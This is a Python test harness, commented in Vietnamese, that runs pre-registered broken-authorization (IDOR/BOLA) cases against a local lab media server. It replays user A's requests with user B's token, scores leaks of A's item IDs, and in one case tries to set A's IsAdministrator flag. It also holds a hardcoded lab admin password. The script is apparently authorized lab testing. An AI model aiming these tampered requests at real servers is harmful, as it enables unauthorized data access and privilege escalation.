"""E3: chạy các ca T1–T8 đã ghi trước trong TIEU_CHI.md, mỗi ca gồm đường cơ sở (chủ đối tượng) và yêu cầu sửa tham số.

python3 e3_bola.py http://127.0.0.1:8097 server/state.json e3/ket_qua.json
Chỉ chạy với máy chủ cục bộ của phòng lab.
"""
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE, STATE, OUT = sys.argv[1:4]
assert urllib.parse.urlsplit(BASE).hostname in ("127.0.0.1", "localhost")
st = json.load(open(STATE))
A, B = st["userA"], st["userB"]
ADMIN_PW = ("labadmin", "lab-admin-pass-1")


def req(method, path, token, body=None, dev="lab-e3"):
    auth = f'MediaBrowser Client="apiscan-lab", Device="lab", DeviceId="{dev}", Version="1.0"'
    if token:
        auth += f', Token="{token}"'
    data = json.dumps(body).encode() if body is not None else (b"" if method in ("POST", "DELETE") else None)
    r = urllib.request.Request(BASE + path, data=data, method=method,
                               headers={"Authorization": auth, "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(r, timeout=60) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def admin_token():
    s, b = req("POST", "/Users/AuthenticateByName", None, {"Username": ADMIN_PW[0], "Pw": ADMIN_PW[1]}, "lab-admin")
    return json.loads(b)["AccessToken"]


ADM = admin_token()
ia, pl = A["item"], A["playlist"]
a_ids = set(A["items"])
cases = [
    ("T1", "API1", "GET", f"/Items/{ia}?userId={A['id']}", A, f"/Items/{ia}?userId={B['id']}"),
    ("T1b", "API1", "GET", f"/Items/{ia}?userId={A['id']}", A, f"/Items/{ia}?userId={A['id']}"),
    ("T2", "API1", "GET", f"/Items?userId={A['id']}&recursive=true", A, f"/Items?userId={A['id']}&recursive=true"),
    ("T3a", "API1", "GET", f"/Items/{ia}/Images/Primary", A, f"/Items/{ia}/Images/Primary"),
    ("T3b", "API1", "GET", f"/Items/{ia}/Download", A, f"/Items/{ia}/Download"),
    ("T4a", "API1", "GET", f"/Items/{pl}?userId={A['id']}", A, f"/Items/{pl}?userId={B['id']}"),
    ("T4b", "API1", "GET", f"/Playlists/{pl}/Items?userId={A['id']}", A, f"/Playlists/{pl}/Items?userId={B['id']}"),
    ("T5a", "API1", "POST", f"/UserPlayedItems/{ia}?userId={A['id']}", A, f"/UserPlayedItems/{ia}?userId={A['id']}"),
    ("T5b", "API1", "POST", f"/UserFavoriteItems/{A['items'][2]}?userId={A['id']}", A,
     f"/UserFavoriteItems/{A['items'][2]}?userId={A['id']}"),
    ("T6", "API1", "GET", f"/DisplayPreferences/usersettings?userId={A['id']}&client=emby", A,
     f"/DisplayPreferences/usersettings?userId={A['id']}&client=emby"),
    ("T7a", "API3", "GET", f"/Users/{A['id']}", A, f"/Users/{A['id']}"),
    ("T7b", "API3", "GET", "/Users", "admin", "/Users"),
    ("T8a", "API5", "GET", "/Sessions", "admin", "/Sessions"),
    ("T8b", "API5", "GET", "/System/Info", "admin", "/System/Info"),
    ("T8c", "API5", "GET", "/System/Endpoint", "admin", "/System/Endpoint"),
    ("T8d", "API5", "DELETE", "/Videos/ActiveEncodings?deviceId=x&playSessionId=x", "admin",
     "/Videos/ActiveEncodings?deviceId=x&playSessionId=x"),
    ("T8e", "API5", "POST", f"/Users/{A['id']}/Policy", "admin", f"/Users/{A['id']}/Policy"),
]

results = []
for cid, grp, method, base_path, owner, attack_path in cases:
    body = None
    if cid == "T8e":
        s, raw = req("GET", f"/Users/{A['id']}", ADM)
        body = json.loads(raw)["Policy"]
        body["IsAdministrator"] = True
        body_note = "Policy hiện tại của userA với IsAdministrator=true"
    owner_tok = ADM if owner == "admin" else owner["token"]
    if cid in ("T5a", "T5b", "T8e"):
        base = ("bỏ qua (yêu cầu ghi: chỉ chạy bản sửa tham số rồi kiểm tra trạng thái)", None)
    else:
        s, raw = req(method, base_path, owner_tok, body)
        base = (s, raw[:300].decode("utf-8", "replace"))
    s2, raw2 = req(method, attack_path, B["token"], body, dev="lab-userB")
    txt = raw2.decode("utf-8", "replace")
    leaked = [i for i in a_ids | {pl} if i in txt]
    results.append({"ca": cid, "nhom": grp, "phuong_thuc": method, "duong_co_so": base_path,
                    "co_so_ma": base[0], "co_so_trich": base[1], "sua_tham_so": attack_path,
                    "token": "userB", "ma": s2, "trich": txt[:400], "id_cua_A_trong_phan_hoi": leaked,
                    "kich_thuoc": len(raw2)})
    print(f"{cid:4} {method:6} {attack_path[:70]:70} cơ sở={base[0]} → userB={s2} lộ_id_A={len(leaked)}")

s, raw = req("GET", f"/Items/{ia}?userId={A['id']}", A["token"])
ud = json.loads(raw).get("UserData", {}) if s == 200 else {}
s3, raw3 = req("GET", f"/Items/{A['items'][2]}?userId={A['id']}", A["token"])
ud3 = json.loads(raw3).get("UserData", {}) if s3 == 200 else {}
s4, raw4 = req("GET", f"/Users/{A['id']}", ADM)
after = {"T5a_userA_item_played": ud.get("Played"), "T5b_userA_item3_favorite": ud3.get("IsFavorite"),
         "T8e_userA_is_admin": json.loads(raw4)["Policy"]["IsAdministrator"] if s4 == 200 else None}
print("trạng thái sau ca ghi:", after)

written = {"T5a": after["T5a_userA_item_played"], "T5b": after["T5b_userA_item3_favorite"],
           "T8e": after["T8e_userA_is_admin"]}
for r in results:
    if r["ca"] in written:
        changed = written[r["ca"]] is True and r["ma"] < 300
        r["de_xuat"] = "lỗ hổng" if changed else ("an toàn" if r["ma"] in (401, 403, 404) else "cần xem tay")
    elif r["id_cua_A_trong_phan_hoi"] and r["ma"] < 300:
        r["de_xuat"] = "lỗ hổng"
    elif r["ma"] in (401, 403, 404) or r["ma"] >= 300:
        r["de_xuat"] = "an toàn"
    else:
        r["de_xuat"] = "cần xem tay"
    print(f"{r['ca']:4} → {r['de_xuat']}")

with open(OUT, "w", encoding="utf-8") as f:
    json.dump({"base": BASE, "trang_thai_sau_ghi": after, "ket_qua": results,
               "ghi_chu": "de_xuat do máy chấm theo TIEU_CHI.md; ca 'cần xem tay' chấm lại bằng tay"},
              f, ensure_ascii=False, indent=1)
